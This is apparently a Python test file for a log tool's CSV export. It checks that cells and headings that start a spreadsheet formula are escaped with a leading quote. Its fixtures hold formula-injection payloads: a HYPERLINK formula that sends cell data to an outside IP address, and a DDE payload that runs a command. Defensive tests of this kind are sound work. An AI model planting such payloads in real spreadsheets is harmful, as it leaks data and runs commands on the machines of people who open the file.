"""`--format csv`: headings and cells that a spreadsheet would run as a formula get a
leading `'`, as in the server's export. Field names and values come from whoever sent
the events."""

import csv
import io

from trailgrep.cli import output

LINK = '=HYPERLINK("http://198.51.100.9/?"&B2,"Open")'
DDE = "+cmd|' /C calc'!A0"
AT = "@SUM(1+1)"


def rows_of(text):
    return list(csv.reader(io.StringIO(text, newline="")))


def test_a_heading_that_starts_a_formula_is_guarded():
    columns = [(name, name) for name in ("plain", LINK, DDE, AT, "-5")]
    heading, row = rows_of(output.to_csv([{"plain": "v", LINK: "x", DDE: "y", AT: "z",
                                           "-5": "n"}], columns))
    assert heading == ["plain", "'" + LINK, "'" + DDE, "'" + AT, "-5"]
    assert row == ["v", "x", "y", "z", "n"]


def test_a_cell_that_starts_a_formula_is_guarded_and_a_number_is_not():
    columns = [("a", "a"), ("b", "b"), ("c", "c"), ("d", "d"), ("e", "e"), ("f", "f")]
    row = {"a": LINK, "b": "-5", "c": -5, "d": "+1e3", "e": "-", "f": "\t=1+1"}
    heading, cells = rows_of(output.to_csv([row], columns))
    assert heading == ["a", "b", "c", "d", "e", "f"]
    assert cells == ["'" + LINK, "-5", "-5", "+1e3", "-", "'\t=1+1"]


def test_other_values_are_written_as_before():
    columns = [("a", "a"), ("b", "b"), ("c", "c"), ("d", "d")]
    text = output.to_csv([{"a": None, "b": True, "c": ["=x", 1], "d": "plain, text"}], columns)
    assert rows_of(text) == [["a", "b", "c", "d"], ["", "true", '["=x",1]', "plain, text"]]
    assert output.to_csv([], columns) == "a,b,c,d\n"
